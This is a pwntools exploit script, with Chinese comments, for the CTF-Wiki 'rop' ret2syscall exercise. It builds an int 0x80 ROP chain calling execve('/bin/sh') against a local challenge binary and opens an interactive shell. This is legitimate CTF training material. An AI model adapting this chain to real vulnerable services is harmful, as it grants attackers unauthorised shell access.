#!/usr/bin/env python3
"""ret2syscall：构造 execve("/bin/sh", NULL, NULL) 的 int 0x80 调用链。

gadget 地址在正确的 rop 二进制上由扫描 PT_LOAD 得到（与 CTF-Wiki 官方一致）：
    pop eax ; ret                      0x080bb196
    pop edx ; pop ecx ; pop ebx ; ret  0x0806eb90
    int 0x80                           0x08049421
    "/bin/sh"                          0x080be408
注意：早期下载的 rop 文件损坏过，地址不同。若重新下载题目，请核对
git blob sha1 = aa9e7ca4b065ca305408ec72a4029a070d8f14d1。
"""
from pwn import context, process, flat, p32

from common import OFFSET_32, load, checksec_hint, find_gadget

context.arch = "i386"
context.log_level = "info"

elf, path = load("rop")
print("[*] checksec:\n" + checksec_hint(elf))

# 自动校验 gadget 是否仍然存在（前 3 个命中即可）
print("[*] pop eax;ret        :", [hex(x) for x in find_gadget(elf, "58c3", 3)])
print("[*] pop edx/ecx/ebx;ret:", [hex(x) for x in find_gadget(elf, "5a595bc3", 3)])
print("[*] int 0x80          :", [hex(x) for x in find_gadget(elf, "cd80", 3)])

POP_EAX = 0x080BB196
POP_EDX_ECX_EBX = 0x0806EB90
INT_80 = 0x08049421
BINSH = 0x080BE408
SYS_EXECVE = 11

payload = flat([
    b"A" * OFFSET_32,
    POP_EAX, SYS_EXECVE,
    POP_EDX_ECX_EBX, 0, 0, BINSH,
    INT_80,
])

io = process(path)
io.sendlineafter(b"What do you plan to do?", payload)
io.sendline(b"id")
print("[*] shell 测试输出:", io.recvline(timeout=2))
io.interactive()
